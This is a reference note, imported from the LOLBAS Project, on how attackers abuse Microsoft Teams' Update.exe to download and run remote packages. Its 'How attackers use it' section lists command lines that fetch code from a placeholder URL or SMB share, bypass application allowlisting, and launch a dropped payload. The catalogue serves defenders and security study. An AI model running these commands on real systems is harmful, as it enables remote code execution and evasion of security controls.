---
title: "Update.exe (LOLBin)"
type: tool
status: imported
tags: [lolbas, lolbin, awl-bypass, download, execute]
---
# Update.exe

Binary to update the existing installed Nuget/squirrel package. Part of Microsoft Teams installation.

## How attackers use it
- **Download** (T1218): The above binary will go to url and look for RELEASES file and download the nuget package.
  `Update.exe --download {REMOTEURL}`
- **AWL Bypass** (T1218): The above binary will go to url and look for RELEASES file, download and install the nuget package.
  `Update.exe --update={REMOTEURL}`
- **Execute** (T1218): The above binary will go to url and look for RELEASES file, download and install the nuget package.
  `Update.exe --update={REMOTEURL}`
- **AWL Bypass** (T1218): The above binary will go to url and look for RELEASES file, download and install the nuget package via SAMBA.
  `Update.exe --update={PATH_SMB:folder}`
- **Execute** (T1218): The above binary will go to url and look for RELEASES file, download and install the nuget package via SAMBA.
  `Update.exe --update={PATH_SMB:folder}`
- **AWL Bypass** (T1218): The above binary will go to url and look for RELEASES file, download and install the nuget package.
  `Update.exe --updateRollback={REMOTEURL}`
- **Execute** (T1218): The above binary will go to url and look for RELEASES file, download and install the nuget package.
  `Update.exe --updateRollback={REMOTEURL}`
- **AWL Bypass** (T1218): Copy your payload into %userprofile%\AppData\Local\Microsoft\Teams\current\. Then run the command. Update.exe will execute the file you copied.
  `Update.exe --processStart {PATH:.exe} --process-start-args "{CMD:args}"`

## Normal locations
- `C:\Users\<username>\AppData\Local\Microsoft\Teams\update.exe`

Related: [[lolbins]]

_Source: LOLBAS Project (https://lolbas-project.github.io), GPL-3.0. Imported automatically._
